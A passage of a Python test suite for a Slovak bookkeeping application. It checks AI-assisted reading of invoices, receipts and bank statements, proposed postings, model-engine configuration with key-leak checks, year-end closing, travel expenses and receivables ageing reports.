        assert mz["decision"] == "payroll" and (md_["kind"], md_["status"], md_["date_tax"], md_["file_name"]) == ("MZ", "proposed", "2026-11-30", "mzdy_rekapitulacia_2026-11.pdf")
        got = sorted((e["md"], e["d"], e["amount"]) for e in md_["entries"])
        assert got == sorted([("521", "331", 5400.0), ("527", "331", 120.0), ("527", "331", 198.0), ("331", "336.1", 518.88), ("331", "336.2", 220.8), ("524", "336.1", 1392.96),
                              ("524", "336.2", 607.2), ("331", "342", 612.45), ("342", "331", 100.0), ("331", "379", 150.0), ("527", "472", 32.4)]) and all(e["status"] == "draft" for e in md_["entries"])
        k331 = round(sum(e["amount"] * (1 if e["d"] == "331" else -1) for e in md_["entries"] if "331" in (e["md"], e["d"])), 2)
        assert k331 == 4315.87 and "kontrola nevyšla" not in md_["ai_note"] and "na výplatu 4315.87" in md_["ai_note"] and md_["meta"]["payroll"]["source"] == "read"
        again = read(up("mzdy_rekapitulacia_2026-11.pdf"))["documents"][0]
        assert again["decision"] == "ask" and "už sú v programe" in doc(again["id"])["ai_note"]
        from app import intake as _intake
        _e, _diff = _intake.payroll_entries({**md_["meta"]["payroll"], "net": 4300.0}, "2026-11-30")
        assert _diff == 15.87
        # dobropis: pôvodná faktúra toho istého dodávateľa podľa čísla, rovnaký VS, záporné sumy
        cn = read(up("dobropis_papiernictvo.pdf"))["documents"][0]
        cd = doc(cn["id"])
        assert cn["decision"] == "book" and cd["total"] == -79.34 and cd["vs"] == "20260471" and cd["ext_number"] == "D2026012" and cd["meta"]["read"]["credit_of"]["id"] == f["id"]
        assert "dobropis k faktúre 20260471" in cd["ai_note"], [(e["md"], e["d"], e["amount"]) for e in cd["entries"]]
        assert sorted((e["md"], e["d"], e["amount"]) for e in cd["entries"]) == [("321", "343", 14.84), ("321", "501", 64.5)] and {e["ref"] for e in cd["entries"]} == {"20260471"}
        # Word a Excel: model dostane text súboru; bez modelu doklad čaká s vysvetlením
        wd = doc(read(up("faktura_preklady.docx"))["documents"][0]["id"])
        assert (wd["partner"], wd["ext_number"], wd["total"], wd["status"]) == ("Preklady Vzor, s. r. o.", "2026-0158", 216.0, "proposed") and {e["md"] for e in wd["entries"]} <= {"518", "501", "548"}
        xd = doc(read(up("vyuctovanie_sluzieb_2026-11.xlsx"))["documents"][0]["id"])
        assert (xd["partner"], xd["ext_number"], xd["total"]) == ("Správa budov Vzor, s. r. o.", "FV2611045", 153.75) and "343" in {e["md"] for e in xd["entries"]}
        nomodel = C.post(U + f"/documents/{up('faktura_preklady_druha.docx', blob('faktura_preklady.docx'))['id']}/read?wait=1&model=0").json()      # ten istý malý súbor pod tým istým menom sa druhý raz odmietne
        assert nomodel["documents"] == [] and "Word a Excel" in nomodel["error"]
        # dva bloky na jednej fotke: dva doklady z jedného súboru
        two = read(up("foto_dva_bloky.jpg"))["documents"]
        td = [doc(x["id"]) for x in two]
        assert [x["decision"] for x in two] == ["book", "book"] and sorted(x["total"] for x in td) == [24.6, 96.9] and {x["file_name"] for x in td} == {"foto_dva_bloky.jpg"}
        assert {x["partner"] for x in td} == {"Železiarstvo Vzor", "Kvetinárstvo Vzor"} and all("v súbore je viac dokladov (2)" in x["ai_note"] for x in td)
        assert {n: x for n, x in expect.items()} == {**expect, "blok_phm.png": b["decision"], "faktura_hotel.pdf": h["decision"], "zmluva_o_dielo.pdf": z["decision"]}
        lst = {x["id"]: x for x in C.get(U + "/documents?status=inbox,proposed").json()}
        assert lst[h["id"]]["read"] == "ask" and lst[z["id"]]["read"] == "skip" and lst[h["id"]]["waiting"] is False
        # 4. bankový výpis v PDF: úhrady sa spárujú ako pri camt.053; platba kartou bez VS sa navrhne na zaúčtovaný blok podľa sumy a názvu
        assert C.post(U + f"/documents/{b['id']}/post").status_code == 200
        up_v = up("vypis_2026-12.pdf")
        v = read(up_v)["documents"][0]
        vd = doc(v["id"])
        assert v["decision"] == "statement" and vd["kind"] == "BV" and vd["status"] == "proposed" and vd["file_name"] == "vypis_2026-12.pdf" and vd["bank"]["closing"] == 23016.75
        assert C.get(U + f"/documents/{up_v['id']}").status_code == 404           # doklad zo schránky nahradil bankový výpis
        rows = {e["amount"]: e for e in vd["entries"]}
        assert (rows[4920.0]["md"], rows[4920.0]["d"]) == ("221", "311") and (rows[98.4]["md"], rows[98.4]["d"]) == ("321", "221") and rows[6.0]["md"] == "568"
        assert (rows[49.2]["md"], rows[49.2]["d"], rows[49.2]["partner"]) == ("321", "221", "Čerpacia stanica Vzor, s. r. o.") and all(e["status"] == "draft" for e in vd["entries"])
        assert "začiatočný stav a pohyby dávajú konečný stav" in vd["ai_note"] and "Spárované: 2 saldokonto" in vd["ai_note"]
        again = read(up("vypis_2026-12.pdf"))["documents"][0]                    # ten istý výpis druhýkrát sa nenačíta
        assert again["decision"] == "ask" and "už načítaný" in doc(again["id"])["ai_note"]
        bad = smp.statement_pdf(smp.ME["iban"], "13/2026", "2026-12-12", "2026-12-13", 100.0, [("2026-12-12", -10.0, "Niekto", None, None, "platba")])
        (tmp_path / "zaznamy" / f"read_{engine.digest(bad)}.json").write_text(json.dumps({"documents": [{"type": "bank_statement", "statement": {
            "iban": smp.ME["iban"], "opening": 100.0, "closing": 70.0, "rows": [{"date": "2026-12-12", "amount": -10.0, "name": "Niekto"}]}}]}), encoding="utf8")
        x = read(up("vypis_zly.pdf", bad))["documents"][0]                       # stavy nesedia s pohybmi: čítanie je neúplné, nič sa nenačíta
        assert x["decision"] == "ask" and "rozdiel 20.00" in doc(x["id"])["ai_note"] and doc(x["id"])["kind"] == "FP"
        # 5. záznam o odoslaniach: kto, ktorý doklad, aký súbor a koľko - bez obsahu dokladu
        log = C.get(U + "/ai").json()
        assert log["total"]["calls"] == len(log["rows"]) >= 10 and all(r["purpose"] == "read" and r["engine"] == "replay" and r["ok"] for r in log["rows"])
        first = next(r for r in log["rows"] if r["doc"] == vd["number"])
        assert first["sent"]["files"] == [{"name": "vypis_2026-12.pdf", "type": "pdf", "bytes": len(blob("vypis_2026-12.pdf"))}] and set(first["sent"]) == {"files", "text_chars"}
        # 6. archívy: každý súbor je vlastný doklad, systémové súbory sa vynechajú; RAR bez nástroja povie, čo robiť
        a = up("doklady_2026-12.zip")
        # súbory archívu už boli nahraté jednotlivo vyššie: ten istý súbor sa druhýkrát nenahrá, archív povie ktorý a prečo
        assert a["documents"] == [] and [x["name"] for x in a["skipped"]] == ["faktura_papiernictvo.pdf", "blok_phm.png", "zmluva_o_dielo.pdf"] and all("druhýkrát sa nenahráva" in x["reason"] for x in a["skipped"])
        import io, zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("vnutri.zip", blob("doklady_2026-12.zip"))
            zf.writestr("vypis.xml", (ROOT / "sample" / "vypis_camt053_2026-11.xml").read_bytes())
            zf.writestr("hotel.pdf", blob("faktura_hotel.pdf") + b"\n% druhy exemplar")      # iný súbor než ten nahratý vyššie
        a2 = up("mix.zip", buf.getvalue())
        assert [x["file_name"] for x in a2["documents"]] == ["hotel.pdf"] and {x["name"] for x in a2["skipped"]} == {"vnutri.zip", "vypis.xml"} and "už načítaný" in " ".join(x["reason"] for x in a2["skipped"])
        assert C.post(U + "/inbox?filename=x.rar", content=b"Rar!\x1a\x07\x00" + b"\x00" * 40).status_code == 400
        assert C.post(U + "/inbox?filename=prazdny.zip", content=b"PK\x05\x06" + b"\x00" * 18).status_code == 400
        assert reader.sniff((ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes()) == "xml" and reader.sniff(b"PK\x03\x04....[Content_Types].xml", "bez_pripony") == "office"
        wait = C.get(U + "/ai").json()["waiting"]
        assert {x["id"] for x in a["documents"]} <= set(wait) and C.post(U + "/ai/read-inbox").json()["waiting"] == len(wait)       # fronta je v testoch vypnutá: nič sa nezaradí
    finally:
        C.put("/api/v1/ai", json={"engine": "off", "replay": ""})
        C.patch(U, json={"ai_read": 0})
        for d in C.get(U + "/documents?status=inbox,proposed").json():
            if d["source"] in ("upload", "bank") and d["date_issue"] >= "2026-12-05":
                C.delete(U + f"/documents/{d['id']}")


def test_model_engines_requests_key_and_evaluation_tool(tmp_path):
    """Stroje: Anthropic dostane PDF ako dokument a fotku ako obrázok, rozhranie OpenAI (lokálny model) text PDF; kľúč je len v prostredí
    a nikde sa nevracia; odpoveď s neznámym účtom sa zahodí. Nástroj tools/ai_eval.py pracuje na kópii údajov."""
    import importlib.util, subprocess, sys, hashlib
    from app import ai, db, engine, reader
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(smp)
    smp.build(tmp_path)
    company = db.one("SELECT * FROM companies WHERE id=?", (CID,))
    sent, real_post = [], engine._post
    answer = {"documents": [{"type": "invoice", "supplier": {"name": "X s. r. o.", "ico": "12 345 678"}, "customer": {"ico": "99999999"}, "number": "F1", "date_issue": "2026-12-01", "total": "12,30",
                             "lines": [{"name": "služba", "base": 10, "rate": 23, "vat": 2.3}], "confidence": 0.9}]}
    try:
        assert C.put("/api/v1/ai", json={"engine": "anthropic", "model": "claude-test"}).json()["ready"] is False        # bez kľúča nie je pripravený
        os.environ["DENNIK_AI_KEY"] = "tajny-kluc-123"
        pub = C.get("/api/v1/ai").json()
        assert pub["ready"] and pub["key_present"] and pub["leaves"] and "tajny" not in json.dumps(pub) and "tajny" not in engine.CONFIG.read_text(encoding="utf8")
        def fake(url, headers, body):
            sent.append((url, headers, body))
            if "anthropic" in url:
                return {"content": [{"type": "thinking", "thinking": "..."}, {"type": "text", "text": "Tu je odpoveď: " + json.dumps(answer)}], "usage": {"input_tokens": 1200, "output_tokens": 300}}
            return {"choices": [{"message": {"content": json.dumps(answer)}}], "usage": {"prompt_tokens": 900, "completion_tokens": 200}}
        engine._post = fake
        pdf, png = (tmp_path / "faktura_papiernictvo.pdf").read_bytes(), (tmp_path / "blok_phm.png").read_bytes()
        r = reader.read(pdf, "f.pdf", company, None, "test", True)
        url, headers, body = sent[-1]
        assert url == "https://api.anthropic.com/v1/messages" and headers["x-api-key"] == "tajny-kluc-123" and body["model"] == "claude-test"
        assert headers["anthropic-version"] == "2026-10-21" and "temperature" not in body and body["max_tokens"] == 16000
        # skúška spojenia: krátka otázka bez údajov firmy; chyba stroja príde ako zrozumiteľná správa, kľúč v nej nie je
        answer_backup = dict(answer); answer.clear(); answer.update({"ok": True})
        t = C.post("/api/v1/ai/test").json()
        assert t == {"ok": True, "model": "claude-test", "tokens_in": 1200, "tokens_out": 300, "ms": t["ms"]} and "99999999" not in json.dumps(sent[-1][2], ensure_ascii=False)
        engine._post = lambda u, h, b: {"content": [{"type": "text", "text": '{"ok": tr'}], "stop_reason": "max_tokens", "usage": {}}
        bad = C.post("/api/v1/ai/test")
        assert bad.status_code == 400 and "nezmestila" in bad.json()["detail"] and "tajny" not in bad.text
        tl = [dict(r) for r in db.q("SELECT ok, company_id, doc_id, error FROM ai_log WHERE purpose='test' ORDER BY id")]
        assert [r["ok"] for r in tl] == [1, 0] and all(r["company_id"] is None and r["doc_id"] is None for r in tl) and "nezmestila" in tl[1]["error"]
        engine._post = fake; answer.clear(); answer.update(answer_backup)
        kinds = [b["type"] for b in body["messages"][0]["content"]]
        assert kinds == ["text", "document"] and body["messages"][0]["content"][1]["source"]["media_type"] == "application/pdf" and "99999999" in body["messages"][0]["content"][0]["text"]
        d = r["documents"][0]
        assert (d["supplier"]["ico"], d["total"], d["triage"]["decision"]) == ("12345678", 12.3, "book") and r["log"][0]["tokens_in"] == 1200 and r["log"][0]["ok"] == 1
        reader.read(png, "b.png", company, None, "test", True)
        img = sent[-1][2]["messages"][0]["content"][1]
        assert img["type"] == "image" and img["source"]["media_type"] == "image/jpeg"
        # lokálny model cez rozhranie OpenAI: adresa na tomto počítači, doklady neopúšťajú kanceláriu; text PDF ide ako text
        loc = C.put("/api/v1/ai", json={"engine": "openai", "model": "qwen2.5vl:7b", "url": "http://localhost:11434/v1", "price_in": "0,1", "price_out": 0.5}).json()
        assert loc["ready"] and loc["leaves"] is False and loc["price_in"] == 0.1
        reader.read(pdf, "f.pdf", company, None, "test", True)
        url, headers, body = sent[-1]
        assert url == "http://localhost:11434/v1/chat/completions" and [p["type"] for p in body["messages"][1]["content"]] == ["text", "text"] and "Papiernictvo" in body["messages"][1]["content"][1]["text"]
        reader.read(png, "b.png", company, None, "test", True)
        assert sent[-1][2]["messages"][1]["content"][1]["image_url"]["url"].startswith("data:image/jpeg;base64,")
        # predkontácia modelom: neznámy účet alebo kód DPH sa zahodí a ostane návrh pravidiel; výpadok modelu príjem nezastaví
        doc = {"id": None, "kind": "FP", "partner_id": None, "total": 123.0, "text": "nezaraditeľná vec", "meta": None, "ext_number": "X1"}
        answer.clear(); answer.update({"lines": [{"account": "999", "base": 100, "vat_code": "N23"}], "confidence": 0.9, "note": "x"})
        pr = ai.propose(CID, doc, use_model=True, log=[])
        assert pr["engine"] == "pravidlá+história" and "model nedostupný" in pr["note"]
        answer.update({"lines": [{"account": "501", "base": 100, "vat_code": "N23", "rate": 23, "text": "materiál", "pp": 0}], "confidence": 0.85, "note": "spotreba materiálu"})
        pr = ai.propose(CID, doc, use_model=True, log=[])
        assert pr["engine"] == "qwen2.5vl:7b" and pr["lines"][0]["account"] == "501" and pr["confidence"] == 0.85
        def down(url, headers, body):
            raise engine.EngineError("Model je nedostupný: spojenie odmietnuté")
        engine._post = down
        r = reader.read(pdf, "f.pdf", company, None, "test", True)                # model neodpovedá: text PDF prečíta program
        assert r["error"].startswith("Model je nedostupný") and r["engine"] == "program (text PDF)" and r["log"][0]["ok"] == 0
    finally:
        engine._post = real_post
        os.environ.pop("DENNIK_AI_KEY", None)
        C.put("/api/v1/ai", json={"engine": "off", "model": "", "url": "", "price_in": "", "price_out": ""})
    # vyhodnotenie na zaúčtovaných dokladoch: beží na kópii, pôvodná databáza sa nezmení
    db.commit()
    src = pathlib.Path(os.environ["DENNIK_DATA"])
    before = hashlib.md5((src / "dennik.sqlite").read_bytes()).hexdigest()
    out = subprocess.run([sys.executable, str(ROOT / "tools" / "ai_eval.py"), "--data", str(src), "--company", str(CID), "--csv", str(tmp_path / "e.csv")],
                         capture_output=True, text=True, encoding="utf8", env={**os.environ, "PYTHONIOENCODING": "utf8"})
    assert out.returncode == 0 and "zhoda účtu aj DPH" in out.stdout and "pravidlá+história" in out.stdout, out.stdout + out.stderr
    assert hashlib.md5((src / "dennik.sqlite").read_bytes()).hexdigest() == before and (tmp_path / "e.csv").read_text(encoding="utf-8-sig").startswith("doklad;datum;partner")


def test_year_end_checklist_and_income_tax_posting():
    """kontrola pred uzavretím roka - návrhy a nezaúčtované odpisy uzavretie zastavia, ostatné (395, pokladnica v mínuse,
    chýbajúca daň z príjmov, decembrový výpis) sú upozornenia; daň z príjmov sa doúčtuje jedným krokom 591 / 341."""
    from app import db
    cid = C.post("/api/v1/companies", json={"name": "Kontrola roka s. r. o.", "vat_payer": 0, "year": 2061}).json()["id"]
    V = f"/api/v1/c/{cid}"
    for e in ({"date": "2061-03-01", "md": "311", "d": "602", "amount": 20000}, {"date": "2061-04-01", "md": "501", "d": "211", "amount": 50},
              {"date": "2061-05-01", "md": "221", "d": "395", "amount": 30}):
        assert C.post(V + "/entries", json=e).status_code == 200
    ck = C.get(V + "/year-close/checks").json()
    by = {c["code"]: c for c in ck["checks"]}
    assert ck["errors"] == 0 and by["drafts"]["level"] == "ok" and by["acct_395"]["level"] == "warn" and "30,00" in by["acct_395"]["text"]
    assert by["cash"]["level"] == "warn" and "-50,00" in by["cash"]["items"][0]["label"] and "01.04.2061" in by["cash"]["items"][0]["label"]
    assert by["income_tax"]["level"] == "warn" and ck["income_tax"] > 0 and by["bank"]["level"] == "warn"
    tax = ck["income_tax"]
    d = C.post(V + "/year-close/income-tax").json()
    assert d["status"] == "posted" and [(e["md"], e["d"], e["amount"], e["date"]) for e in d["entries"]] == [("591", "341", tax, "2061-12-31")]
    ck = C.get(V + "/year-close/checks").json()
    assert {c["code"]: c["level"] for c in ck["checks"]}["income_tax"] == "ok" and ck["income_tax"] is None and C.post(V + "/year-close/income-tax").status_code == 400
    # návrh v roku je chyba: rok sa neuzavrie, kým tam je
    eid = C.post(V + "/entries", json={"date": "2061-06-01", "md": "518", "d": "321", "amount": 10}).json()["id"]
    db.run("UPDATE entries SET status='draft' WHERE id=?", (eid,)); db.commit()
    ck = C.get(V + "/year-close/checks").json()
    assert ck["errors"] == 1 and ck["checks"][0]["level"] == "err" and ck["checks"][0]["items"]
    r = C.post(V + "/year-close")
    assert r.status_code == 400 and "Rok sa nedá uzavrieť" in r.json()["detail"]
    db.run("DELETE FROM entries WHERE id=?", (eid,)); db.commit()
    assert C.post(V + "/year-close").status_code == 200 and C.get(V + "/year-close/checks").json()["closed"] is True


def test_travel_expenses_rates_reductions_posting_and_inbox_document():
    """Cestovné náhrady (zákon č. 283/2002 Z. z.): pásma tuzemského stravného a sumy podľa dňa cesty (oznámenia 280/2025 a 255/2026),
    krátenie za jedlo zo sumy pre pásmo nad 18 h, zahraničné stravné 25 / 50 / 100 %, vozidlo za začatý km, doklad zo schránky, 512 / 333."""
    calc = lambda **kw: C.post(U + "/trips/calc", json=kw).json()
    day = lambda a, b: calc(start=f"2026-12-10 {a}", end=f"2026-12-10 {b}")["days"][0]["home"]
    assert [day("08:00", "12:59"), day("08:00", "13:00"), day("06:00", "18:00"), day("06:00", "18:01"), day("05:00", "23:00"), day("05:00", "23:30")] == [0, 9.8, 9.8, 14.6, 14.6, 21.7]
    assert calc(start="2026-11-30 06:00", end="2026-11-30 12:00")["days"][0]["home"] == 9.3            # do 30. 11. 2026 platí oznámenie 280/2025
    assert C.post(U + "/trips/calc", json={"start": "2025-11-10 06:00", "end": "2025-11-10 16:00"}).status_code == 400      # staršia suma v tabuľke nie je
    two = calc(start="2026-12-10 06:00", end="2026-12-11 20:30", meals={"2026-12-11": "R", "2026-12-10": "ROV"}, car={"km": 212.4, "cons": 6.2, "price": 1.6},
               items=[{"text": "hotel", "amount": "180"}], advance=100)
    assert [(d["hours_home"], d["home"]) for d in two["days"]] == [(18.0, 0.0), (20.5, 16.28)]          # 14,60 - 100 % z 21,70 = 0; 21,70 - 25 % = 16,275 nahor
    assert (two["car"]["base"], two["car"]["fuel"], two["other"], two["total"], two["to_pay"]) == (66.67, 21.13, 180.0, 284.08, 184.08)
    fo = calc(start="2026-12-10 06:00", end="2026-12-11 20:30", meals={"2026-12-11": "R"},
              foreign={"country": "AT", "rate": 45, "currency": "CZK", "fx": 25, "out": "2026-12-10 08:00", "back": "2026-12-11 14:00"})
    assert [(d["hours_home"], d["hours_abroad"], d["home"], d["abroad"]) for d in fo["days"]] == [(2.0, 16.0, 0.0, 45.0), (6.5, 14.0, 9.8, 33.75)]
    assert fo["meal_abroad_cur"] == 78.75 and fo["meal_abroad"] == 3.15 and fo["currency"] == "CZK"
    short = calc(start="2026-12-10 06:00", end="2026-12-10 20:00", foreign={"rate": 40, "out": "2026-12-10 07:00", "back": "2026-12-10 12:30"})
    assert short["days"][0]["abroad"] == 10.0 and short["days"][0]["home"] == 9.8                       # 5,5 h v zahraničí = 25 %; 8,5 h v SR = pásmo 5 až 12 h
    assert C.post(U + "/trips/calc", json={"start": "2026-12-10 06:00", "end": "2026-12-10 20:00", "foreign": {"rate": 0}}).status_code == 400
    # doklad zo schránky (hotel na meno osoby) ako riadok vyúčtovania: v schránke je vybavený bez účtovania
    inbox = C.post(U + "/inbox", content=b"%PDF-1.4 hotel", headers={"x-filename": "hotel.pdf"}).json()
    did = inbox["id"] if "id" in inbox else inbox["documents"][0]["id"]
    assert C.patch(U + f"/documents/{did}", json={"total": 180, "text": "Hotel Vzor, 1 noc", "date_issue": "2026-12-11"}).status_code == 200
    body = {"person": "Ing. Peter Demo", "account": "333", "place": "Košice", "purpose": "rokovanie", "start": "2026-12-10 06:00", "end": "2026-12-11 20:30",
            "meals": {"2026-12-11": "R"}, "car": {"km": 212.4, "cons": 6.2, "price": 1.6}, "advance": 100, "from_doc": did}
    assert C.post(U + "/trips", json={**body, "person": ""}).status_code == 400
    t = C.post(U + "/trips", json=body).json()
    assert t["number"] == "CP2026-001" and t["status"] == "draft" and t["items"] == [{"text": "Hotel Vzor, 1 noc", "amount": 180.0, "doc_id": did}]
    assert t["calc"]["total"] == round(14.6 + 16.28 + 66.67 + 21.13 + 180, 2) == 298.68
    dd = C.get(U + f"/documents/{did}").json()
    assert dd["status"] == "settled" and "CP2026-001" in dd["meta"]["settled"]["reason"] and C.post(U + f"/documents/{did}/unsettle").status_code == 400
    p = C.post(U + f"/trips/{t['id']}/post").json()
    ents = C.get(U + f"/documents/{p['doc_id']}").json()["entries"]
    assert p["status"] == "posted" and {(e["md"], e["d"]) for e in ents} == {("512", "333"), ("333", "335")} and all(e["status"] == "posted" for e in ents)
    assert round(sum(e["amount"] for e in ents if e["md"] == "512"), 2) == 298.68 and [e["amount"] for e in ents if e["d"] == "335"] == [100.0]
    assert C.put(U + f"/trips/{t['id']}", json=body).status_code == 400 and C.delete(U + f"/trips/{t['id']}").status_code == 400
    assert C.post(U + f"/documents/{p['doc_id']}/unpost").status_code == 400                           # doklad vyúčtovania sa vracia cez vyúčtovanie
    lst = C.get(U + "/trips").json()
    assert [(r["number"], r["total"], r["to_pay"], r["doc_number"]) for r in lst["rows"]] == [("CP2026-001", 298.68, 198.68, p["doc_number"])] and lst["rates"]["km"][-1]["osobne"] == 0.313
    u = C.post(U + f"/trips/{t['id']}/unpost").json()
    assert u["status"] == "draft" and u["doc_id"] is None and C.get(U + f"/documents/{p['doc_id']}").status_code == 404
    # riadok s dokladom odobratý z vyúčtovania: doklad sa vráti do schránky; zmazanie vyúčtovania
    back = C.put(U + f"/trips/{t['id']}", json={k: v for k, v in body.items() if k != "from_doc"}).json()
    assert back["items"] is None and C.get(U + f"/documents/{did}").json()["status"] == "inbox"
    assert C.post(U + f"/trips/{t['id']}/documents/{did}").json()["calc"]["other"] == 180.0
    assert C.delete(U + f"/trips/{t['id']}").status_code == 200 and C.get(U + f"/documents/{did}").json()["status"] == "inbox" and C.get(U + "/trips").json()["rows"] == []
    # DPH z bloku za ubytovanie (zjednodušená faktúra, § 74 ods. 3 zákona o DPH): 512 základ, 343 daň; neznámy kód sa odmietne
    one = {"start": "2026-12-10 06:00", "end": "2026-12-10 20:00"}
    v = calc(**one, items=[{"text": "ubytovanie, blok z e-kasy", "amount": 105, "vat_code": "n5b"}])
    assert v["items"][0]["vat"] == 5.0 and v["items"][0]["vat_code"] == "N5B" and v["vat"] == 5.0 and v["total"] == 119.6
    assert C.post(U + "/trips/calc", json={**one, "items": [{"amount": 10, "vat_code": "XX"}]}).status_code == 400
    t2 = C.post(U + "/trips", json={**one, "person": "Ing. Peter Demo", "place": "Žilina", "items": [{"text": "ubytovanie, blok z e-kasy", "amount": 105, "vat_code": "N5B"}]}).json()
    p2 = C.post(U + f"/trips/{t2['id']}/post").json()
    e2 = C.get(U + f"/documents/{p2['doc_id']}").json()["entries"]
    assert sorted((e["md"], e["d"], e["amount"]) for e in e2) == [("343", "333", 5.0), ("512", "333", 14.6), ("512", "333", 100.0)]
    assert [e["vat_code"] for e in e2 if e["md"] == "343"] == ["N5B"]
    # sadzby zahraničného stravného podľa krajín (opatrenie MF SR č. 401/2012 Z. z., znenie od 30. 1. 2026)
    ct = C.get(U + "/trip-countries").json()
    by = {k["krajina"]: (k["mena"], k["sadzba"]) for k in ct["krajiny"]}
    assert len(by) == 193 and by["Česko"] == ("CZK", 600.0) and by["Rakúsko"] == ("EUR", 45.0) and by["Japonsko"] == ("JPY", 6500.0) and "401/2012" in ct["zdroj"] and len(ct["cestna_doprava"]) == 31
    # vyúčtovanie na podpis
    from pypdf import PdfReader
    import io as _io
    pdf = C.get(U + f"/trips/{t2['id']}/statement.pdf")
    txt = " ".join((pg.extract_text() or "") for pg in PdfReader(_io.BytesIO(pdf.content)).pages)
    assert pdf.status_code == 200 and len(PdfReader(_io.BytesIO(pdf.content)).pages) == 1
    assert all(x in txt for x in (t2["number"], "Ing. Peter Demo", "Žilina", "119,60", "255/2026", "Dátum a podpis")), txt[:400]
    # doklad pri karte majetku: pripojenie podľa čísla, odkaz z dokladu, odpojenie
    aid = C.post(U + "/assets", json={"name": "Stroj k dokladu", "account": "022", "date_in": "2026-12-05", "cost": 4200, "acc_months": 48}).json()["asset"]["id"]
    ln = C.post(U + "/links", json={"obj": "asset", "obj_id": aid, "number": p2["doc_number"]}).json()
    assert [x["id"] for x in ln] == [p2["doc_id"]] and C.post(U + "/links", json={"obj": "asset", "obj_id": aid, "number": "NIE-JE"}).status_code == 400
    assert [(l["obj"], l["obj_id"]) for l in C.get(U + f"/documents/{p2['doc_id']}").json()["links"]] == [("asset", aid)]
    assert C.delete(U + f"/links/{ln[0]['link_id']}").status_code == 200 and C.get(U + f"/links?obj=asset&obj_id={aid}").json() == []


def test_open_items_as_at_ageing_inventory_reversal_and_period_comparison():
    """Review F: saldokonto k dňu bez technických zápisov uzávierky a s pásmami splatnosti, inventúrny súpis proti hlavnej knihe (G15),
    rozpustenie časového rozlíšenia a rezerv k 1. 1. (G17), porovnanie dvoch období (G20)."""
    from pypdf import PdfReader
    import io as _io
    cid = C.post("/api/v1/companies", json={"name": "Inventúra s. r. o.", "ico": "55555555", "vat_payer": 0, "year": 2062}).json()["id"]
    V = f"/api/v1/c/{cid}"
    fv = lambda no, day, due, amount, partner: C.post(V + "/documents", json={"kind": "FV", "partner": partner, "ext_number": no, "vs": no, "date_issue": day, "date_due": due,
                                                                           "lines": [{"account": "602", "base": amount, "vat_code": ""}], "post": True})
    for no, day, due, amount, partner in (("62001", "2062-03-01", "2062-03-15", 1000, "Odberateľ A"), ("62002", "2062-11-20", "2062-12-20", 400, "Odberateľ A"),
                                          ("62003", "2062-12-10", "2063-01-10", 250, "Odberateľ B"), ("62004", "2061-11-01", "2061-11-15", 90, "Odberateľ B")):
        assert fv(no, day, due, amount, partner).status_code == 200, no
    from app import db as _db
    pid = {p["name"]: p["id"] for p in _db.q("SELECT id, name FROM partners WHERE company_id=?", (cid,))}
    assert C.post(V + "/entries", json={"date": "2062-12-05", "md": "221", "d": "311", "amount": 300, "partner_id": pid["Odberateľ A"], "ref": "62001"}).status_code == 200
    assert C.post(V + "/entries", json={"date": "2062-12-28", "md": "311", "d": "648", "amount": 7}).status_code == 200            # bez partnera a symbolu
    ag = C.get(V + "/reports/ageing?side=R&date_to=2062-12-31").json()
    rows = {r["partner"]: r for r in ag["rows"]}
    assert (rows["Odberateľ A"]["over"], rows["Odberateľ A"]["d30"], rows["Odberateľ A"]["total"]) == (0.0, 400.0, 1100.0) and rows["Odberateľ A"]["d360"] == 700.0
    assert (rows["Odberateľ B"]["not_due"], rows["Odberateľ B"]["over"]) == (250.0, 90.0) and ag["total"]["total"] == 1447.0 and rows["(bez partnera)"]["not_due"] == 7.0
    assert C.get(V + "/reports/ageing?side=R&date_to=2062-11-30").json()["total"]["total"] == 1490.0          # pred úhradou 300 a pred faktúrou 62003
    inv = C.get(V + "/reports/inventory?account=311&date_to=2062-12-31").json()
    assert (inv["listed"], inv["book"], inv["difference"], len(inv["items"])) == (1447.0, 1447.0, 0.0, 5) and C.get(V + "/reports/inventory?account=501").status_code == 400
    pdf = C.get(V + "/reports/inventory.pdf?account=311&date_to=2062-12-31")
    txt = " ".join((pg.extract_text() or "") for pg in PdfReader(_io.BytesIO(pdf.content)).pages)
    assert pdf.status_code == 200 and all(x in txt for x in ("Inventúrny súpis", "Inventúra s. r. o.", "62002", "1 447,00", "Inventarizačný zápis", "zhoduje")), txt[:300]
    # časové rozlíšenie a rezerva v roku 2062, uzávierka roka, saldokonto k 31. 12. ostáva (technické zápisy 702 / 311 sa nepočítajú)
    for e in ({"date": "2062-12-31", "md": "381", "d": "518", "amount": 120, "text": "Poistenie 2063"}, {"date": "2062-12-31", "md": "548", "d": "323", "amount": 300, "text": "Rezerva na audit"},
              {"date": "2062-12-31", "md": "502", "d": "383", "amount": 80, "text": "Energie 12/2062"}, {"date": "2062-06-30", "md": "385", "d": "602", "amount": 50, "text": "Nevyfakturované"},
              {"date": "2062-09-30", "md": "602", "d": "385", "amount": 50, "text": "Vyfakturované"}):
        assert C.post(V + "/entries", json=e).status_code == 200
    r = C.post(V + "/year-close", json={})                              # rok 2061 má zápis a nie je uzavretý: najprv ten
    assert r.status_code == 400 and "najprv uzavri rok 2061" in r.json()["detail"]
    tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance").json()["rows"]}
    assert tb["311"]["ps"] == 90.0 and tb["431"]["ps"] == -90.0          # predbežné počiatočné stavy z neuzavretého roka 2061
    assert C.post(V + "/year-close?year=2061", json={}).status_code == 200
    assert C.post(V + "/year-close", json={}).status_code == 200
    assert C.get(V + "/reports/ageing?side=R&date_to=2062-12-31").json()["total"]["total"] == 1447.0
    assert C.get(V + "/reports/ageing?side=R&date_to=2063-01-05").json()["total"]["total"] == 1447.0 and len(C.get(V + "/reports/open-items").json()) == 5
    # rok 2063: návrh rozpustenia k 1. 1. - tri dvojice so zostatkom, vyrovnaná dvojica 385 / 602 nie
    assert C.patch(V, json={"year": 2063}).status_code == 200
    rv = C.get(V + "/year-open/reversal").json()
    assert sorted((r["md"], r["d"], r["amount"]) for r in rv["rows"]) == [("323", "548", 300.0), ("383", "502", 80.0), ("518", "381", 120.0)] and rv["total"] == 500.0
    d = C.post(V + "/year-open/reversal").json()
    assert (d["kind"], d["status"], d["date_tax"], len(d["entries"])) == ("ID", "proposed", "2063-01-01", 3) and all(e["status"] == "draft" for e in d["entries"])
